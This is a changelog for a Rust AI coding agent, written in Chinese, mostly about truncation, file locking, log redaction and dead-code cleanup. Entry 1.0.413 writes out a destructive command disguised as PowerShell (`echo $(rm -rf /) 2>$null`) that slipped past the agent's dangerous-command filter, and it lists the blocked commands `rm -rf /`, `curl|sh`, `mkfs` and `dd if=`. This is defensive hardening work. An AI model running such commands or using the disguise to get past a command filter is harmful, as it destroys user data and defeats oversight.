  `oversized_compaction.rs` / `token_counter.rs`（仅**调用**既有封顶函数，未改其实现）；
  未改 `run()`；未改 `is_parallelizable` 判定口径；未放宽/收紧任何 `parallelizable`
  标记；未把 Phase A 判定不可达的能力硬塞进并发侧；未全仓 `cargo fmt`
  （仅格式化本轮改动区域——基线 `agent.rs` 本身有 9 处既有未格式化区域，
  本轮前后数量一致，未借机改动无关代码）。

## [CLI/GUI 1.0.421] - 2026-10-02

### Summary of changes

- **截断阈值收敛（完成 P1「收敛执行器截断」）**。承接 v1.0.420，本版处理剩余两类问题：

  **1) 流式缓冲截断不再以半行开头**。`append_bg_line`（后台输出追加）与两个
  `tokio::spawn` 的 stdout 读取任务，其 `truncate_at` 此前只对齐到**字符边界**，
  未对齐**行边界**——缓冲区首行可能是从中间切断的半行。该缓冲内容会经
  `read_tool_result` 回读给模型，缺头的代码会诱导模型产出语法错误。
  这与 v1.0.420 修的静态截断是**同一类缺陷，只是发生在流式路径**，本版一并修掉。

  **2) 超硬限阈值归一**。新增 `TRUNCATE_BODY_BYTES`（= `TRUNCATE_DEFAULT_MAX_BYTES`
  = 50KB）作为**工具输出正文的唯一上限**，把 `search_files` 的两处
  `120_000` / `80_000` 归到它。此前这两处是 50KB 硬上限的 **2.4 倍 / 1.6 倍**——
  输出先膨胀到 120KB，才轮到 `guard_context_overflow` 的 50KB 收口，
  中间白白构造并丢弃大块缓冲。

  常量注释里明确区分了两类不同性质的裁剪，避免再被混为一谈：
  - **给模型看多少** → 受 `TRUNCATE_BODY_BYTES`（50KB）约束
  - **进程内缓冲多大** → 后台流式 900KB，与前者无关

- **一处认知修正：`truncate_at` 的「方向相反」不是缺陷**。实施阶段核实，这 3 处
  位于**实时流式缓冲**（逐行读 stdout 推进共享 buffer）。流式场景下
  **保留最新输出、丢弃最旧输出才是正确语义**——用户看长任务时要知道的是
  刚才发生了什么，不是最初那 900KB；且它已插入 `"...[output truncated]...\n"`
  标记行，不存在"无标记的残缺输出"。因此**未改其方向**，只补了行边界对齐。

- **测试**（新增 2 个）：
  - 流式缓冲截断后，标记之后必须是**完整行**（每行 39 字符 + 换行，断言首字符为 `L`）
  - `TRUNCATE_BODY_BYTES` 必须等于 50KB 硬上限，防止将来又出现超限值

  注：新测试曾因把 `append_bg_line` 写成模块级函数而编译失败（它是
  `impl ToolExecutor` 的关联函数，须经 `ToolExecutor::` 调用），已修正。

- **验证**：tools 336 passed / 1 failed（既有 `test_run_command_background`，
  全量并行下时序敏感、单独跑通过）；`cargo clippy --all-targets` 零警告。

- **本批之后停止**。剩余项均已评估为「收益不足或风险偏高」，留给后续：
  中间截断档位（30~25,000）仍散落 · 低风险可做；
  `safe_compaction_cutoff` 双实现合并（收益仅防未来漂移，且落在事故驱动区）；
  `should_auto_compact` 死代码（牵涉 6 处配置写入点，需整套处理）；
  `step_execute` Phase B 结构合并（1,663 行，高风险，需专门会话）；
  MCP OAuth（需先确认需求）；后台压缩档与输出提交节流
  （后者需注意批量化 token 事件会破坏 GUI 打字机效果）。

## [CLI/GUI 1.0.420] - 2026-10-02

### Summary of changes

- **工具输出截断不再返回半行（收敛 P1「执行器截断」的第一层）**。

  `truncate_output_smart`（**19 个调用点**，全仓使用最广的截断函数）的头部用
  `safe_truncate`、尾部用裸字符边界对齐——两者**只保证 UTF-8 字符边界，不保证行边界**，
  因此会切出半行。半行 JSON / 半行代码会让模型据此产出语法错误，属于
  「工具输出污染模型输出」的隐性故障（对标 Pi `truncate.ts` 明确要求
  "Never returns partial lines"）。

  本版保留该函数原有的语义（错误行优先 → 60% 头 + 40% 尾）与输出格式，
  只把**头尾都吸附到行边界**，一次改动让全部 19 个调用点同时受益。
  错误行优先那条路径本来就基于 `content.lines()`，是行安全的，未受影响。

  **顺带修掉一处实现错误**（由新增测试暴露）：行首判定不能用
  「`s[i] != '\n'`」当作「在行中间」——换行符之后的第一个字符**本身就是行首**。
  正确判定是 `i == 0 || s[i-1] == '\n'`。修复前 `tail_from_line_boundary(s, i)`
  在传入的 `i` 恰为行首时会错误地跳到下一行，白丢一整行内容。

  **测试**（新增 3 个）：
  - 属性测试：对 5 个刻意选在行中间的 `max_bytes`，断言输出的每一行都能在原文中
    找到——直接锁定「绝不返回半行」，比断言具体截断文案更强；
  - 首行就超预算时返回空串而非半行；
  - 两个行边界辅助函数的边界行为（含上述行首判定）。

  注：首次运行按 `truncate` 过滤时**漏跑了**新增的行边界用例（其函数名不含该词），
  是全量运行才暴露的。教训：**新增测试后要用全量过滤跑一次**，
  按业务词过滤会漏掉命名不同的用例。

- **验证**：tools 334 passed / 1 failed（既有 `test_run_command_background`，
  全量并行下时序敏感、单独跑通过）；`cargo clippy --all-targets` 零警告。

- **本批未做**（留待后续）：`log_entry` 改异步 + 提交层顺序、`safe_compaction_cutoff`
  双实现合并、后台压缩档、输出提交节流、`should_auto_compact` 死代码清理
  （该项牵涉 6 处配置管道写入点，只删方法会留下只写字段，需整套处理）。
  `step_execute` Phase B 结构合并仍待专门会话。

## [CLI/GUI 1.0.419] - 2026-10-02

### Summary of changes

- **写工具按文件串行（把 `file_mutation_queue` 从死代码接线为活防线）**。至此全仓零引用模块清零。

  **为什么现在需要它**：`parallelizable = false` 只管**单轮内**的工具循环，管不到跨子代理。
  而 `run_subagents_parallel` 用 `JoinSet` 真正并发跑多个子代理
  （`MAX_CONCURRENT_AGENTS = 4`），**所有子代理共享同一个 `Arc<ToolExecutor>`**，
  `general` 子代理工具集含 `write_file`/`edit_file`，且**无 worktree 目录隔离**——
  于是「两个子代理同时改同一个文件」是**今天就存在的真实并发写**。

  **语义（不是"让同一文件并行写"，恰恰相反）**：
  - 同一文件 → **串行**。`edit_file` 的读-改-写在单次工具调用内完成
    （新鲜读取 → 替换 → 原子写），整段持锁，因此不会出现
    「A 读 → B 读 → A 写 → B 写」的**静默丢更新**。
  - 不同文件 → **互不阻塞**，完整保留并发度。

  原子写（tmp + `sync_all` + rename）此前已能防"文件写坏"，但**防不了丢更新**——
  两个子代理各自基于旧内容计算，后写者覆盖先写者，且不报错。

  **改动**：
  1. 模块从 `cncoder-core` 迁至 `cncoder-tools`——它要守在工具执行路径上，
     而依赖方向是 core → tools，tools 不能反向依赖 core。模块本身只依赖
     std + tokio，迁移无副作用。
  2. `ToolExecutor` 新增 `file_queue: Arc<FileMutationQueue>`，
     `new_with_policy` / `clone_isolated` / `clone_shared_with_fresh_token` 三处构造
     **一律共享同一实例**（`Arc::clone`）。这一点是正确性前提：
     **可以被复制的锁就不是锁**——新建独立队列会让同一文件出现两把互不相干的锁，
     互斥直接失效。
  3. 新增 `lock_affected_files()`，在 `match_tool_and_execute_inner` 分发前取锁。
     复用既有的 `extract_affected_files()`（`:3378`，v1.0.405 起就只对
     `write_file`/`edit_file` 返回路径，对 `run_command` 返回空）。
     多路径按**字典序**获取以避免 AB-BA 死锁（当前可达写工具只影响 1 个文件，
     排序无额外开销）。

  **死锁安全性已核实**：`execute_write_file` / `execute_edit_file` 的签名里**没有**
  executor 参数，无法重入 `execute()`；`run_command` 虽持有 executor，但
  `extract_affected_files` 对它返回空，故不取锁。

  **测试**（模块 9 个，全过）：同文件 4 个并发读-改-写，读到的前置值必须是
  0/1/2/3 且互不相同（若交错必然出现重复值 → 丢更新）；不同文件并发峰值必须为 2；
  等价路径拼写（`a/./b.txt` 与 `a/c/../b.txt`）必须是同一把锁——该用例用
  `tokio::time::timeout` 判定，因为 tokio Mutex 不可重入，直接 await 第二次
  会把测试挂死。

- **验证**：tools 331 passed / 1 failed、core 1919 passed / 1 failed
  （均为既有失败：`test_run_command_background` 全量并行下时序敏感、
  `test_p01_prepare_request_passing_gate`）；`cargo clippy --all-targets` 零警告。

  测试数账目：core 1925→1919（`file_mutation_queue` 原有 6 个测试随模块迁走）、
  tools 322→331（新增 9 个）。

- **全仓零引用模块清零**：本版之后，原 10 个 / 7,724 行死代码已全部处置
  （8 个删除、`log_redact` 与 `file_mutation_queue` 接线为活防线）。

## [CLI/GUI 1.0.418] - 2026-10-02

### Summary of changes

本版含两块内容：**安全修复**（真实密钥泄露）与**死代码治理收尾**。

- **🔴 安全修复：Gemini API Key 会随错误 URL 落进日志文件**。

  `mask_url_secrets` 的敏感参数名清单里有 `api_key` 却**没有 `key`**，而 Gemini 恰好把
  Key 拼在 query 上（`{base}/models/{m}:streamGenerateContent?alt=sse&key={api_key}`）。
  该 URL 经 `reqwest` 错误的 `Display` 进入 `tracing::warn!` → 落盘到
  `~/.cncoder/logs/`。Gemini 是 GUI 设置里推荐的 provider，此路径命中率高。
  另：`mask_url_secrets` 此前**没有任何测试**。

  修复：清单补 `key`（匹配用字面 `key=`，会一并命中 `monkey=` 这类极少出现的名字——
  宁可过度脱敏，不冒漏密钥风险）。新增 3 个测试，首个用 Gemini 真实 URL 形态断言。

- **日志层统一脱敏（把 `log_redact` 从死代码接线为活防线）**。

  `mask_url_secrets` 只在 provider 的**错误构造点**被调用，且依赖"已知参数名"清单——
  任何新增 provider、或把 URL 塞进 `tracing::info!("{:?}")` 的地方都会绕过它。
  现新增 `RedactingWriter` 包在 `LogWriter` 之外，**落盘前**抹掉 URL 的整段 query。
  它不依赖参数名清单，能兜住清单里没有、以后也不会加进去的参数。

  两个设计要点：
  1. **按 flush 边界而非 write 边界脱敏**。tracing 的 fmt layer 每事件写完即 flush，
     按 flush 冲刷能拿到完整行；若按 write 处理，缓冲区恰好从 URL 中间切断就会漏掉
     密钥（切在 `?` 之前则完全失效），强行处理还会切坏跨块的多字节 UTF-8。
     设 64KB 缓冲上限防异常情况下无限增长。
  2. **不调用 `sanitize_log_value`**——它会把内容截断到 160 字符，那是给结构化字段值
     设计的，用在日志行上会毁掉诊断信息。只取其中的 URL 脱敏能力。

  **顺带修掉 `redact_url_queries` 的一个真实缺陷**（接线后由回归测试暴露）：
  原实现按空格分词、只对**整词**以 `http://`/`https://` 开头的 token 生效。
  但实际日志里 URL 极少是独立一词——`url=https://…`、`("https://…")` 等粘连形态
  **完全失效**。已重写为整串扫描 scheme 位置，query 终点遇空白或 `" ' ) , }` 即止。
  终止符刻意**不含 `>`**：脱敏标记本身就是 `?<redacted>`，把 `>` 当终止符会让第二次
  处理同一串时留下孤立 `>`，破坏幂等性（日志写入器每次 flush 都调用，必须幂等）。

- **删除 6 个零引用死模块，净减 6,340 行**。承接 v1.0.416 的分诊，按「有用且缺少→接线 /
  有用但已有更好替代→留更好的 / 没用→删除」原则处置：

  | 删除 | 行数 | 理由 |
  |---|---:|---|
  | `plan_dag.rs` | 1,826 | **文件头谎称**"已通过 Agent 工具链注册为 `plan_dag_*` 系列工具"，实际注册表 0 匹配；能力被已落盘 + 已有 GUI 组件的 `task_tree` + `todo_write` 覆盖；注册表是纯内存进程内全局变量，进程退出即丢 |
  | `telemetry.rs` | 1,407 | 默认关闭且全仓**无任何读取方**（config/CLI/GUI 均无开关）；外发数据属产品/合规决策；数据能力被本地落盘的 `trajectory.rs` 覆盖且无隐私风险 |
  | `productivity.rs` | 1,274 | 与活着的 `usage_accounting.rs`（JSONL 权威账本 + 跨进程锁 + SQLite 投影）及 GUI Dashboard **约 70% 重叠**，重叠字段全部是活实现更权威；接线会造出第二套 token 统计 + 第二个 5 分钟后台定时器 |
  | `setup_hints.rs` | 1,058 | 向导部分与 GUI Settings 重复；`detect_api_key` 只查 7 个硬编码环境变量，与 `config.rs:818-874` 的真实 5 级解析链不符，接线会对用配置文件设 key 的用户**误报** |
  | `active_char_estimate.rs` | 398 | 项目度量上下文用 token 不用字符（`failover.rs:289` 即把 chars 转 token）；`token_counter.rs` 33 处在用且有 LRU + EMA 校准；接线只增 `mark_dirty` 同步负担 |
  | `secret_input.rs` | 377 | CLI **无交互式密钥输入路径**（密钥来自环境变量/配置文件），GUI 已用 `type="password"` 掩码；且其手写 `unsafe` 清零只能覆盖最后一次分配，测试实际未验证清零 |

  死代码总量：10 个 / 7,724 行 → **2 个 / 409 行**（`file_mutation_queue` 待专门设计、
  `log_redact` 本版已接线为活防线）。

  **留档**：`setup_hints` 里的 `detect_disk_space`（Windows `GetDiskFreeSpaceExW` FFI）
  与 `detect_git`（正确使用 `CREATE_NO_WINDOW`）实现扎实，若将来做 `cncoder doctor`
  命令值得重写。`productivity` 的 `code_reviews`/`tests_run`/`lines_changed` 若要，
  应加到已在记录 tool_call 的 `trajectory.rs`。

- **验证**：core lib 1925 passed / 1 failed、cli 50 passed / 0 failed、
  tools 322 passed / 1 failed、models 新增 3 个脱敏测试全过；
  `cargo clippy --all-targets` 四个 crate 零警告。

  既有失败（非本版引入）：`agent::tests::test_p01_prepare_request_passing_gate`；
  `executor::tests::test_run_command_background`（全量并行下时序敏感、单独跑通过）；
  doctest 若干——根因为 `Failed to spawn "rustc.exe": Os { code: 231, "所有的管道范例都在使用中" }`，
  即 Windows 句柄耗尽导致 spawn 失败，**纯环境问题**，失败条数随系统负载波动。

## [CLI/GUI 1.0.417] - 2026-10-02

### Summary of changes

- **补齐 `step_execute` 串/并行双路径的不对称：并发轮次下 EventBus 此前完全收不到工具事件**。这是 P0 计划（`docs/plan-step-execute-dual-path.md`）的 Phase A（只补漏、不做结构合并）。计划列出 6 项「仅存在于串行侧」的能力，逐项核实后判定为 **1 项应补 + 4 项并发侧不可达 + 1 项本就有**（`parallelism_budget` 两侧皆备），本版完成其中的补齐与留证。

  **已补：`publish_tool_started` / `publish_tool_completed`（G7 事件总线）**
  - 此前这两个发布调用只存在于串行分支（`agent.rs` serial_calls）。并发批次一条都不发——而并发工具占实际执行量的绝大多数（`read_file` / `search_files` / `web_search` / `todo_write` / `list_directory` / 全部 MCP 工具均为 `parallelizable(true)`）。后果是静默的：EventBus 基础设施早已铺好（`event_bus.rs` 注明 9 个 publish 便捷函数"已全面接入"），但订阅方（GUI 日志面板、消费统计看板）会漏掉绝大部分工具事件，且不报任何错。
  - 改动位置：Started 放在 `filtered_concurrent` 构造完成**之后**（与串行路径「全部守卫通过后才发布」的语义对齐，保证「发布的 Started 集合 == 实际执行的调用集合」，不产生悬空事件）；Completed 放在并发 Ok 分支的 `ToolCallFinished` 之后。
  - Err 分支**不**发布 Completed——串行侧同样不发布（工具抛异常 ≠ 工具完成），两侧语义保持一致，不在并发侧单独发明新语义。

  **判定为「并发侧不可达」并已在代码内留注释说明（4 项，请勿重复补）**：
  | 能力 | 不可达原因 |
  |---|---|
  | `create_checkpoint`（D3 写操作前检查点） | 触发条件是 `is_file_write_tool`，而注册表中真实存在的写工具（`write_file` / `edit_file`）标记均为 `parallelizable(false)`；`delete_file` / `move_file` / `apply_patch` 等自 v1.0.405 起已从注册表移除 |
  | `task_mutation_observed`（auto_review 门槛） | 触发条件是 `MUTATING_TOOL_NAMES`（`edit_file` / `write_file` / `delete_file` / `move_file`），与上同一批写工具 |
  | `maybe_spawn_background_watch`（后台看护） | 全仓唯一写 `background_id` 的位置是 executor 对 **`run_command`** 的 `ReadOutcome::ConvertedToBackground` 分支，而 `run_command` 标记为 `parallelizable(false)` |
  | `is_anchor_reread_tool`（失败时回读锚点文件） | 触发条件是锚点定位型编辑工具，与上同一批写工具 |

  ⚠️ **升级条件已写进注释**：若将来把写工具（或 `run_command`）标记为 `parallelizable(true)`，必须同时把这 4 项补到并发路径，否则 `/rewind` 会在并发轮次下静默失去回滚点、auto_review 门槛失效、后台进程失管。

  **关于 `create_checkpoint` 的额外核查**（计划要求格外谨慎）：已读 `checkpoint.rs` 确认 `create_checkpoint_background` **非幂等**（每次调用生成新 UUID + git 快照 + per-file 快照 + 写 index + 可能触发 `cleanup()` 淘汰旧检查点），在并发批次中重复创建会加速检查点淘汰、改变落盘行为。鉴于其触发条件在并发侧本就不可达，**本版不动它**——既避免引入上述风险，也避免写无人可达的分支。

- **新增 2 个回归测试**：
  - `test_concurrent_turn_publishes_tool_started_and_completed`：用两个真实存在的临时文件驱动 `read_file` × 2 走并发路径，断言 EventBus 收到 2 组 Started + Completed 且**严格成对**（无悬空 Started）、`success == true`（确保确实验证 Ok 分支）。**已做反向验证**：临时移除两处生产调用后该用例立即失败，证明它真实覆盖并发路径而非空转。
  - `test_write_tools_are_never_parallelizable`：把上表 4 项判定的依赖前提**固化为可执行断言**——注册表中真实存在的写工具与 `run_command` 必须保持 `parallelizable(false)`。这让「写工具并发化」这一破坏前提的改动会在测试阶段即暴露，而不是几个月后以「/rewind 失效」的形式被用户发现。

- **未做（Phase B 结构合并）**：`step_execute` 的串/并行两条路径仍各自维护后处理逻辑。本轮严格限定为「补齐不对称」，未做任何结构合并、未改动 `process_tool_calls`（它已是目标形态：22 行纯调度分叉 + 单一共享后处理管线）、未触碰 `run()` 与压缩/上下文管理模块。剩余重复是否值得处理，待 Phase A 收口后另行评估。

- **基线核对（v1.0.416 → v1.0.417）**：全量 `cargo test -p cncoder-core -p cncoder-tools --no-fail-fast` 与基线**逐条比对无新增失败**。既有问题清单（v1.0.415 起即存在，非本版引入）：`agent::tests::test_p01_prepare_request_passing_gate` 失败；doctest 5 项失败（`context_reference.rs:155` / `log_redact.rs:27` / `util.rs:15` / `agent.rs:87` / `types.rs:759`，均为 rustc spawn `Os code 231`）；`executor::tests::test_run_command_background` 全量并行下时序敏感、单独运行通过。
- **工程环境**：沿用仓库 `ci.yml:22` 约定，本地验证全程 `CARGO_INCREMENTAL=0`（否则会遇增量缓存锁文件 `拒绝访问 (os error 5)` → 对象文件残缺 → 链接期数百个 `LNK2019`，与代码正确性无关）。
- **验证**：`cargo clippy -p cncoder-core --all-targets` 零警告；`pwsh scripts/sync-version.ps1` 同步 4 处版本号至 1.0.417。

## [CLI/GUI 1.0.416] - 2026-10-02

### Summary of changes

- **清理 2 个「重复实现」的死模块，净减 969 行**。承接 v1.0.415 的死代码排查，对 10 个零引用模块逐一分类处置（结论见 `docs/pi-gap-analysis-2026-10.md` §2），本版删除其中**确属重复**的两个：

  | 删除模块 | 行数 | 重复对象（存活且在用） |
  |---|---:|---|
  | `cncoder-core/src/prompt_templates.rs` | 409 | `cncoder-plugins/src/commands.rs`——用户可编辑 `.md` 命令模板，YAML frontmatter + `$ARGUMENTS` 替换 + 目录加载，已接入插件系统 |
  | `cncoder-plugins/src/config_import.rs` | 559 | `cncoder-plugins/src/import_config.rs`（1,246 行，存活）——从 Claude Code / Cursor / Copilot 迁移配置 |

  两者都只有 `pub mod` 声明、零调用点，属于「同一概念做了两遍、接线的那遍有效、未接线的那遍纯占位」。删除前已确认无 `pub use` / re-export 残留。

  **一处能力落差需知**：`prompt_templates` 支持位置参数 `$1` / `$@` / `${@:N}`，而存活的 `commands.rs` 只支持 `$ARGUMENTS`。若将来需要位置参数，应**加到 commands.rs（活的）**，而不是复活那个平行死模块。

- **验证**：`cargo clippy -p cncoder-core -p cncoder-plugins --all-targets` 零警告；死代码复扫从 10 个 / 7,724 行降至 **8 个 / 6,755 行**。

## [CLI/GUI 1.0.415] - 2026-10-02

### Summary of changes

- **工具名纠错建议接入 InvalidTool 主路径（对标 Pi「错误即恢复指令」）**。这是《Pi 对照差距研究报告》里优先级最高、且成本最低的一条：能力其实早已存在，只是挂错了位置。

  **根因**：`cncoder-tools` 的 `suggest_tool_names`（Levenshtein 编辑距离 + 显式别名映射，覆盖模型臆造其他 AI 助手工具名的习惯名，如 `create_file`→`write_file`）此前是私有函数，只被 `executor.rs` 内部两处 registry 未命中分支调用。而 Agent 循环的 InvalidTool 兜底（`agent.rs` step_decide 内）**在更早的位置**拦截未注册工具并直接返回「全量工具清单」——模型幻觉工具名时命中的是这条路径，执行器根本走不到，于是**已有的纠错能力完全用不上**，模型只能拿到一长串工具名反复重试臆造名（代码注释记录过 `create_file` 被连续调用的真实会话）。

  **改动**（3 个文件）：
  - `executor.rs`：`suggest_tool_names` / `format_tool_suggestion` 由私有改为 `pub`，补注 v1.0.415 变更原因。算法与阈值**未动**，4 组既有单测原样通过。
  - `lib.rs`：从 crate 根导出这两个函数。
  - `agent.rs`：
    1. 单个无效工具名的 `tool_result` 反馈与 `ToolCallFinished.error_message` 均插入 `（你是否想调用: X？）`；
    2. **新增「全无效」路径的聚合建议**：把本轮全部无效名的建议去重（`BTreeSet`，字典序稳定）后，以 `特别提示（按名称相似度匹配到的真实工具）: …` 追加到 Error 事件与两条强纠正提示。这条路径正是模型反复臆造工具名的场景，定向建议比再罗列一遍全量清单更能打断重试循环。
    3. 注册表名字只取一次（`registry_names`），同时供全量清单与建议生成器复用。
  **安全性说明**：建议的候选集是注册表真值，别名表亦带 `candidates.contains` 校验，故产出的建议必然是真实存在的工具名，不会把无效名再建议一次。

  **验证**：新增 2 个回归测试。用例名特意选 `reads_file`——canonical 归一（忽略 `-`/`_`）**不会**把它解析成 `read_file`（`readsfile` ≠ `readfile`），但编辑距离为 1 能被建议器命中，因此能精确证明建议来自编辑距离匹配而非「已被提前归一化」。
- **基线核对（对照实验）**：用 `git stash` 做改动前后对照，确认本版**未引入任何新失败**。既有问题清单（v1.0.414 起即存在，非本版引入）：`agent::tests::test_p01_prepare_request_passing_gate` 失败；doctest 5 项失败（`context_reference.rs:155` / `log_redact.rs:27` / `util.rs:15` / `agent.rs:87` / `types.rs:759`）；`executor::tests::test_run_command_background` 在全量并行下不稳定、单独运行通过（时序敏感，非本版触及）。
- **工程环境**：`cargo test` 在本机会因增量编译缓存目录被占用而报 `error deleting lock file ... 拒绝访问 (os error 5)`，进而在链接期产生大量 `LNK2019 无法解析的外部符号`（实测 385 个）。根因是增量会话锁文件写失败导致对象文件残缺，**与代码正确性无关**（`cargo check` 可正常通过）。本仓库 `ci.yml:22` 已设 `CARGO_INCREMENTAL: 0`，本地验证沿用同一约定即可规避。
- **验证**：`cargo test -p cncoder-core` 2051 passed / 1 failed（既有）；`cargo test -p cncoder-tools` 322 passed / 1 failed（既有、不稳定项）；`cargo clippy --all-targets` 对 tools/core 零警告；`pwsh scripts/sync-version.ps1` 同步 4 处版本号至 1.0.415。

## [CLI/GUI 1.0.414] - 2026-10-02

### Summary of changes

- **对标 Pi（coding-agent）核心压缩/截断链路的四项增强**。细细研读参考项目 Pi 最新主线后，识别出四个真实差距并落地，均带回归测试：
  - **上下文溢出识别升级（S1）**：新增 `overflow_detect` 模块，用 30+ 条精确模式（含 Cerebras 无 body 溢出、中文标记、静默溢出、length 零输出）替代旧的零散字符串匹配，并以 NON_OVERFLOW 先置排除限流（"audio input too long, maximum 10 minutes"、"maximum monthly quota" 等良性表述不再误判）；裸 "too long" 必须与 context/window/prompt 共现才算溢出。
  - **压缩水位改用真实 usage 锚定（S2）**：旧实现对全量消息做词法估算（对中文/工具 JSON 偏差大），现以最近一轮推理返回的真实 input/completion token 为锚点（扣除当时 few-shot/system 注入开销、检查时按当前头部加回），后续增量只词法累加；前缀重建、压缩、截断、rewind、set_messages 等 6 类事件自动失效锚点回退词法路径。压缩时机判定随之切到锚定估算，从根上减少"误判超限连环压缩"与"真超限却未压缩"。
  - **输出截断轮的工具调用全部失败化（S3）**：finish_reason 为 length/max_tokens/max_output_tokens/stream_interrupted 时，同批 tool_calls 的参数可能不完整。旧实现仍会照常执行（可能拿着半截 JSON 落盘）。现该批工具一律不执行、逐个补配对的失败 tool 结果并中文反馈模型"本批全部未执行、勿假设任何调用生效、重发完整参数"，保留 assistant 消息不破坏协议，也不计入连续失败；stop_sequence（命中配置停止串）属正常结束，不触发。
  - **压缩摘要程序化累积文件清单（S4）**：对标 Pi `file-operations`——压缩时从工具调用程序化提取 read_file / write_file / edit_file（含别名，run_command/grep/glob/MCP 不臆测）路径，与旧摘要内嵌 `<read-files>` / `<modified-files>` 清单合并去重排序（改过的文件不重复出现在读清单），由程序统一追加到摘要末尾；模型若模仿输出标签会被剥离，杜绝幻觉文件名。清单跨压缩持久累积，每类上限 200 条。
- **两项小增强（S5）**：① edit_file 工具指南对标 Pi 改为三条——old_str 逐字精确（缩进/空白/换行）、唯一前提下尽量短、多匹配必须 start_line/replace_all 不依赖命中第一个；② 工具输出新增与上下文压力无关的**行级硬上限**（对标 Pi truncate.ts：2000 行 / 50KB UTF-8，双限先到先得，只在整行边界截断；首行自身超限时在 UTF-8 字符边界切断并标注），在 guard_context_overflow 入口无条件生效。
- **验证**：workspace 全量测试、clippy（tools/core/gui）、前端 tsc + vite build。

## [CLI/GUI 1.0.413] - 2026-10-02

### Summary of changes

- **安全修复：堵上 412 引入的危险命令检测绕过面**（发布后自查发现）。412 为修复 PowerShell 探查命令误拦，新增 `measure-object`/`>$null` 等 PS 识别特征，使 POSIX 命令替换（`$()`）启发式对 PowerShell 风格命令降火；但构造 `echo $(rm -rf /) 2>$null` 这类"夹带 PS 重定向伪装的 POSIX 破坏命令"时会被整体降火放行。现新增引号/转义感知的 `$(...)` 段提取（正确处理 `$(( ))` 算术展开、嵌套与单双引号），即使整条被识别为 PowerShell，也会对每个子表达式段递归做全套危险判定——段内出现 `rm -rf /`、`curl|sh`、`mkfs`、`dd if=` 等在任何语言中都非良性的命令仍硬拦截；良性 PS 子表达式（`$(hostname)`、`$((git remote 2>$null | Measure-Object).Lines)`、单引号字面量）经测试确认不误杀。
- **交接强化补全到串行 task 路径**。412 的「交付物合同」只在 run_subagents_parallel 任务中追加，单任务 `task` 子代理缺失；现抽取公共函数 `subagent_handoff_contract`，两条派发路径一致追加（explore/general 结构化结论格式、plan 可执行步骤清单格式，调用方已自带合同时不重复）。
- **收尾提醒增加运行时长维度**。子代理除临近迭代上限（剩 3 轮）、Token 预算 85% 外，距 worker 总超时不足 120s 时也会注入一次收尾提醒，覆盖"迭代/Token 未触顶但长时间挂在工具调用上、最终被总超时杀掉"的场景；日志同步输出已运行时长/上限。
- **文案一致性**：GUI 侧上下文窗口设置注释仍写"子代理预算=80%"，更正为 90%。
- **验证**：cncoder-core 库测 2031 项全过、cncoder-tools 194 项全过（含新增 4 条伪装绕过/良性混合回归用例）、clippy、前端 tsc + vite build。

## [CLI/GUI 1.0.412] - 2026-10-02

### Summary of changes

- **run_subagents_parallel 深度优化（高使用频次工具的成功率与可靠性）**：
  - **Token 预算 80%→90%**（`SUBAGENT_BUDGET_NUMERATOR/DENOMINATOR` 9/10，按设置中上下文窗口动态计算），探索/计划/通用三类兜底预算 160K→180K；**迭代上限 100→150 轮**；配套放宽并行批墙钟 600s→1200s、worker 总超时 900s→1500s（略大于批墙钟，使批墙钟先生效以保全同批已完成结果）、工具阶段墙钟 1200s→1800s。
  - **强化子代理→主进程信息交接**（针对真实会话"子代理撞 token 上限只交回探索过程流水账"的问题，三重加固）：① 每个任务 prompt 末尾自动追加「交付物合同」——结论先行、逐条 `文件:行 | 问题 | 证据 | 严重度 | 状态`、边确认边记录、未覆盖事项必须显式列出（plan 类型用可执行步骤清单格式）；② 循环中距迭代上限剩 3 轮或 Token 用量达 85% 时，自动注入一次「收尾提醒」强制停止新探索并输出结构化结论，即使随后触顶也留下可交接成果；③ 父代理收到的汇总新增每任务原始描述对应、Token 明细（输入/输出/合计）、迭代轮数、耗时与并行墙钟，单任务输出中截时明示"头尾结论已保留、可缩小范围重派补查"（整条工具结果若再被外层预算截断，仍走既有的 read_tool_result 暂存恢复机制），汇总行附「失败/触顶任务必须补查、不得当作已完成汇报」的交接要求。
  - **子代理 Token 消耗统计补齐**：逐任务输入/输出 token 在结果块展示，汇总行给全批合计；同时回流父会话 `total_input/output_tokens`（v1.0.392 已回流 state，本版补可见性）。
  - **修复子代理耗时埋点恒为 0**：run_subagents_parallel 与 task 为 agent 层拦截工具、不经执行器，ToolCallFinished 的 duration_ms 此前始终为 0；现入口统一计时回填，真实反映整批耗时。
- **修复 run_command 危险命令误拦截（真实会话工具调用硬失败）**。模型执行 git 远程只读探查命令（含 PowerShell `2>$null`、`Measure-Object` 与形似 POSIX 算术展开的 `$((...))`）被"POSIX 命令替换"启发式误判为危险命令阻止。根因：PowerShell 识别特征未覆盖 `measure-object`/`group-object`/`compare-object` 与 `>$null` 重定向（POSIX 不会重定向到 `$null` 变量）。补齐特征后该命令正确识别为 PowerShell 并放行；POSIX 的 `$()`/反引号命令替换、管道到 sh、rm -rf 系统目录等真危险拦截不受影响，已加回归测试。同链路的 `.git/config` 读取拦截（可能内嵌凭证 URL）保持不变，git 探查经 run_command 路径恢复可用。
- **工具效率与输入缓存复查（量化，不做过度改动）**：对故障会话 116 次工具调用聚合，内置工具全部毫秒级（read_file 44 次共 11ms、search_files 平均 71ms、edit/write 5-11ms），唯一耗时大头 run_command（平均 3.5s）均为真实子进程执行；73 轮推理 prompt 共 393.8 万 token、cache_read 379.2 万，**整体输入缓存命中率 96.3%**。逐轮分析确认低命中轮全部来自当轮新增的大批工具结果（缓存本质限制）、首轮冷启动与一次上下文压缩（压缩后次轮即恢复 98.8%），三层缓存分区（Tier1 静态/Tier2 半动态/Tier3 动态重定位末条 user、会话创建时间）无击穿点，不再改动以避免回归。
- **验证**：workspace 全量测试（含 90% 预算新断言、危险命令回归用例）、clippy、前端 tsc + vite build。

## [CLI/GUI 1.0.411] - 2026-10-02

### Summary of changes

- **修复启用飞书桥接的用户启动即闪退**。与 1.0.409 闪退同根：GUI 启动时飞书自动初始化在 Tauri setup 同步闭包内直接 `tokio::spawn`，该上下文无 Tokio reactor guard，命中 `feishu_enabled && app_id && app_secret` 条件即 panic（"there is no reactor running"）。改为 `tauri::async_runtime::spawn`；config watcher 回调中的飞书 reload 已在 async task 体内、有 runtime 上下文，无需改动。
